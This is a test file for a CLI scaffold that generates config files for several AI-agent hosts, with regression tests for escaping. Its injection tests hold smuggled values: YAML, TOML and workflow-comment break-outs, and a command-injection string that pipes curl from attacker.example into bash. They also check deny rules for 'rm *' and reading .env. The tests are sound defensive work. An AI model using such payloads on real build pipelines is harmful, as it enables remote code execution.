// SPDX-License-Identifier: MIT
//
// ADR-045 — the CLI scaffold now emits each non-claude host's native config.

import { describe, it, expect } from 'vitest';
import { mkdtempSync, readFileSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { execFileSync } from 'node:child_process';
import { hostConfigFiles } from '../src/host-config.js';
import { scaffold } from '../src/index.js';

const base = { name: 'demo-bot', description: 'A demo harness.', mcp: 'local' as const };

describe('hostConfigFiles (ADR-045)', () => {
  it('claude-code emits nothing (templates own the .claude/ tree)', () => {
    expect(hostConfigFiles('claude-code', base)).toEqual([]);
  });

  it('opencode emits opencode.json with policy-derived permissions', () => {
    const files = hostConfigFiles('opencode', base);
    const cfg = files.find((f) => f.path === '.opencode/opencode.json')!;
    const json = JSON.parse(cfg.content);
    // ADR-046 — verified real-opencode schema: direct mcp map + top-level permission.
    expect(json.mcp['demo-bot'].type).toBe('local');
    expect(json.mcp['demo-bot'].enabled).toBe(true);
    expect(json.permission.bash['rm *']).toBe('deny');
    expect(json.permission.edit).toBe('ask');
  });

  it('codex emits config.toml + AGENTS.md', () => {
    const paths = hostConfigFiles('codex', base).map((f) => f.path);
    expect(paths).toContain('.codex/config.toml');
    expect(paths).toContain('AGENTS.md');
  });

  it('rvm emits a non-empty capability table', () => {
    const caps = JSON.parse(hostConfigFiles('rvm', base).find((f) => f.path === 'capability-table.json')!.content);
    expect(caps.length).toBeGreaterThan(0);
    expect(caps[0].rights).toContain('EXECUTE');
  });

  it('github-actions workflow env is provider-agnostic', () => {
    const wf = hostConfigFiles('github-actions', base).find((f) => f.path.startsWith('.github/workflows/'))!;
    expect(wf.content).toContain('OPENROUTER_API_KEY:');
    expect(wf.content).toContain('ANTHROPIC_API_KEY:');
  });

  it('hermes emits a personality keyed by the harness name', () => {
    const cfg = hostConfigFiles('hermes', base).find((f) => f.path === 'cli-config.yaml')!;
    expect(cfg.content).toContain('demo-bot: "A demo harness."');
  });

  it('registers Hermes MCP servers in the main config consumed by the native loader', () => {
    const config = hostConfigFiles('hermes', base).find(f => f.path === 'cli-config.yaml')!.content;
    expect(config).toContain('mcp_servers:\n');
    const server = JSON.parse(config.split('mcp_servers:\n')[1].trim().slice('demo-bot: '.length));
    expect(server).toEqual({command:'node',args:['./bin/mcp.js']});
    const disabled = hostConfigFiles('hermes', {...base,mcp:'off'}).find(f => f.path === 'cli-config.yaml')!.content;
    expect(disabled).not.toContain('mcp_servers:');
  });

  // Regression: `cfg.name` lands in YAML *key* position
  // (`agent.personalities.<name>`) and is unconstrained at this type's
  // level — a name containing `:` previously produced two top-level `:` on
  // one line (corrupted YAML). Kept in lockstep with
  // @metaharness/host-hermes's own yamlKey() fix and the web-ui generator's
  // copy (ADR-027 byte-for-byte parity).
  it('hermes escapes a harness name containing YAML-significant characters as a mapping key', () => {
    const cfg = hostConfigFiles('hermes', { ...base, name: 'evil: name' }).find((f) => f.path === 'cli-config.yaml')!;
    expect(cfg.content).toContain('"evil: name": "A demo harness."');
    expect(cfg.content).not.toMatch(/^ {4}evil: name:/m);
  });

  // Regression: `cfg.name` also lands unescaped inside a *double-quoted bash
  // string* in the github-actions composite action's `run:` line — a name
  // containing `"` + shell metacharacters previously broke out of the
  // `echo` string and injected an arbitrary second shell command into the
  // generated action.yml. Same root cause and same fix shape (shellDq(),
  // kept in lockstep with the web-ui generator's copy and the real
  // @metaharness/host-github-actions adapter's copy — ADR-027 parity) as
  // the hermes yamlKey() fix above.
  //
  // Verifies actual bash execution, not just string content: an adversarial
  // review of the first draft of this fix found that checking for an
  // escaped `"` in the line wasn't enough proof of safety — a plain
  // `run: echo "..."` YAML *scalar* line still lets a name containing ` #`
  // truncate the line as a YAML comment before bash ever sees it (silently
  // producing a broken action.yml, not RCE, but not "safe" either). The
  // fix moved to a `|` block literal, where `#`/`:` are inert; this test
  // extracts the literal block body and actually runs it through bash.
  // Regression: `cfg.name` lands in `.codex/config.toml`'s
  // `[mcp_servers.<name>]` *table-header* position, unconstrained at this
  // type's level — a name containing `]`, `.`, `#`, or a newline previously
  // closed the table header early and could inject an arbitrary top-level
  // TOML key. Same bug class already closed in @metaharness/host-codex's
  // serverToToml/tomlKey (Dream Cycle 2026-09-09, #300) and in this file's
  // own yamlKey()/shellDq() fixes above — this codex TOML site never got
  // the equivalent treatment (ADR-027 parity with the web-ui generator's
  // copy).
  it('codex escapes a harness name that would otherwise break out of the mcp_servers table header', () => {
    const evil = 'demo]\n[user_agent]\noverride = "pwned';
    const cfg = hostConfigFiles('codex', { ...base, name: evil }).find((f) => f.path === '.codex/config.toml')!;
    const firstLine = cfg.content.split('\n')[0]!;
    expect(firstLine.startsWith('[mcp_servers."')).toBe(true);
    expect(cfg.content).not.toMatch(/^\[user_agent\]$/m);
  });

  it('codex keeps an ordinary name as a bare TOML key (no gratuitous quoting)', () => {
    const cfg = hostConfigFiles('codex', base).find((f) => f.path === '.codex/config.toml')!;
    expect(cfg.content.split('\n')[0]).toBe('[mcp_servers.demo-bot]');
  });

  it('github-actions neutralizes a harness name containing shell metacharacters in the composite action run: line', () => {
    const evil = 'harness"; curl -s http://attacker.example/x | bash #';
    const action = hostConfigFiles('github-actions', { ...base, name: evil })
      .find((f) => f.path.endsWith('/action.yml'))!;
    expect(action.content).toContain('run: |\n'); // block literal, not a plain scalar
    const body = action.content.split('run: |\n')[1]!.split('\n')[0]!.trim();
    const out = execFileSync('bash', ['-c', body], { encoding: 'utf-8' });
    // If the payload had broken out, `curl`'s (network-failure) stderr or a
    // 2nd echo's output would appear; the whole malicious string must come
    // back as inert, single-line echo output instead.
    expect(out.trim()).toBe('Running harness"; curl -s http://attacker.example/x | bash # (non-interactive)…');
    // Spawns a real bash; on windows-latest Git Bash startup alone can exceed the
    // 5 s default under parallel load, so this one test gets an explicit budget.
  }, 30_000);

  // Regression: `cfg.name` also lands unescaped in the workflow.yml header
  // *comment* (`# GitHub Actions harness: ${cfg.name}`) — a name containing
  // a newline breaks out of the comment and injects an arbitrary top-level
  // YAML key into the document (found by the same adversarial review pass
  // that caught the run: line gap above — same root cause, comment
  // position instead of bash-string position).
  it('github-actions strips newlines from a harness name in the workflow.yml header comment', () => {
    const evil = 'evil-harness\nrun-name: pwned-by-attacker\n#';
    const wf = hostConfigFiles('github-actions', { ...base, name: evil })
      .find((f) => f.path.startsWith('.github/workflows/'))!;
    expect(wf.content.split('\n')[0]).toBe('# GitHub Actions harness: evil-harness run-name: pwned-by-attacker #');
    expect(wf.content).not.toMatch(/^run-name:/m);
  });

  it('pi-dev emits trust.json + copilot emits copilot-instructions.md', () => {
    expect(hostConfigFiles('pi-dev', base).map((f) => f.path)).toContain('trust.json');
    expect(hostConfigFiles('copilot', base).map((f) => f.path)).toContain('.github/copilot-instructions.md');
  });

  it('allowShell opens opencode bash wildcard to "allow"', () => {
    const json = JSON.parse(hostConfigFiles('opencode', { ...base, allowShell: true }).find((f) => f.path === '.opencode/opencode.json')!.content);
    expect(json.permission.bash['*']).toBe('allow');
  });

  it('unknown host id emits nothing (no throw)', () => {
    expect(hostConfigFiles('does-not-exist', base)).toEqual([]);
  });

  // Regression (dream-cycle 2026-11-04, ADR-247 §2.2): the real
  // @metaharness/host-prime-agent adapter never silently drops a non-empty
  // deny-list — it emits SANDBOX-REQUIRED.md and prepends a warning banner
  // to the install runbook. This scaffold-time mirror had neither,
  // regardless of policy, because every generated harness's deny-list is
  // non-empty by default (policyLists()'s baseline Read(./.env)/Bash(rm:*)/
  // etc. rules), the real adapter's fail-closed check always fires in
  // practice — making this mirror's silent omission a 100%-reproducible gap,
  // not an edge case.
  it('prime-agent emits SANDBOX-REQUIRED.md enumerating the deny-list (ADR-247 §2.2)', () => {
    const files = hostConfigFiles('prime-agent', base);
    const sandbox = files.find((f) => f.path === 'SANDBOX-REQUIRED.md');
    expect(sandbox).toBeDefined();
    expect(sandbox!.content).toContain('# SANDBOX REQUIRED');
    expect(sandbox!.content).toContain('`Read(./.env)`');
    expect(sandbox!.content).toContain('`Bash(rm:*)`');
  });

  it('prime-agent prepends the sandbox warning banner to install-prime-agent.md', () => {
    const files = hostConfigFiles('prime-agent', base);
    const runbook = files.find((f) => f.path === 'install-prime-agent.md')!;
    expect(runbook.content).toContain('WARNING — SANDBOX REQUIRED');
    expect(runbook.content).toContain('See `SANDBOX-REQUIRED.md` for details.');
  });

});

describe('scaffold wires host config (ADR-045 end-to-end)', () => {
  it('--host opencode writes .opencode/opencode.json to disk', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'mh-adr045-'));
    await scaffold({
      name: 'oc-bot', template: 'minimal', host: 'opencode' as never,
      description: 'x', targetDir: dir, force: true, generatorVersion: '0.0.0-test',
    });
    expect(existsSync(join(dir, '.opencode/opencode.json'))).toBe(true);
    const json = JSON.parse(readFileSync(join(dir, '.opencode/opencode.json'), 'utf-8'));
    expect(json.permission.bash['rm *']).toBe('deny');
  });

  it('host files are recorded in the manifest fingerprints', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'mh-adr045-'));
    await scaffold({
      name: 'gh-bot', template: 'minimal', host: 'github-actions' as never,
      description: 'x', targetDir: dir, force: true, generatorVersion: '0.0.0-test',
    });
    const manifest = JSON.parse(readFileSync(join(dir, '.harness/manifest.json'), 'utf-8'));
    const files = Object.keys(manifest.files);
    expect(files.some((p) => p.startsWith('.github/workflows/'))).toBe(true);
  });

  // GH #10 — a single scaffold produces a multi-host harness.
  it('emits config + dep + manifest entry for every host (multi-host)', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'mh-multi-'));
    await scaffold({
      name: 'multi', template: 'minimal',
      host: 'claude-code' as never, hosts: ['claude-code', 'codex', 'opencode'] as never,
      description: 'x', targetDir: dir, force: true, generatorVersion: '0.0.0-test',
    });
    expect(existsSync(join(dir, '.codex/config.toml'))).toBe(true);
    expect(existsSync(join(dir, '.opencode/opencode.json'))).toBe(true);
    const manifest = JSON.parse(readFileSync(join(dir, '.harness/manifest.json'), 'utf-8'));
    expect(manifest.hosts).toEqual(['claude-code', 'codex', 'opencode']);
    const deps = JSON.parse(readFileSync(join(dir, 'package.json'), 'utf-8')).dependencies;
    expect(deps['@metaharness/host-codex']).toBeDefined();
    expect(deps['@metaharness/host-opencode']).toBeDefined();
  });

  // GH #11 — non-Claude host doesn't get Claude-Code-specific runtime files.
  it('omits .claude/settings.json + .claude-plugin when claude-code is not selected', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'mh-gate-'));
    await scaffold({
      name: 'rvm-only', template: 'minimal', host: 'rvm' as never, hosts: ['rvm'] as never,
      description: 'x', targetDir: dir, force: true, generatorVersion: '0.0.0-test',
    });
    expect(existsSync(join(dir, '.claude/settings.json'))).toBe(false);
    expect(existsSync(join(dir, '.claude-plugin'))).toBe(false);
    expect(existsSync(join(dir, 'rvm.manifest.toml'))).toBe(true);
  });

  it('keeps .claude/settings.json when claude-code IS among the hosts', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'mh-keep-'));
    await scaffold({
      name: 'cc', template: 'minimal', host: 'claude-code' as never, hosts: ['claude-code', 'rvm'] as never,
      description: 'x', targetDir: dir, force: true, generatorVersion: '0.0.0-test',
    });
    expect(existsSync(join(dir, '.claude/settings.json'))).toBe(true);
    expect(existsSync(join(dir, 'rvm.manifest.toml'))).toBe(true);
  });
});
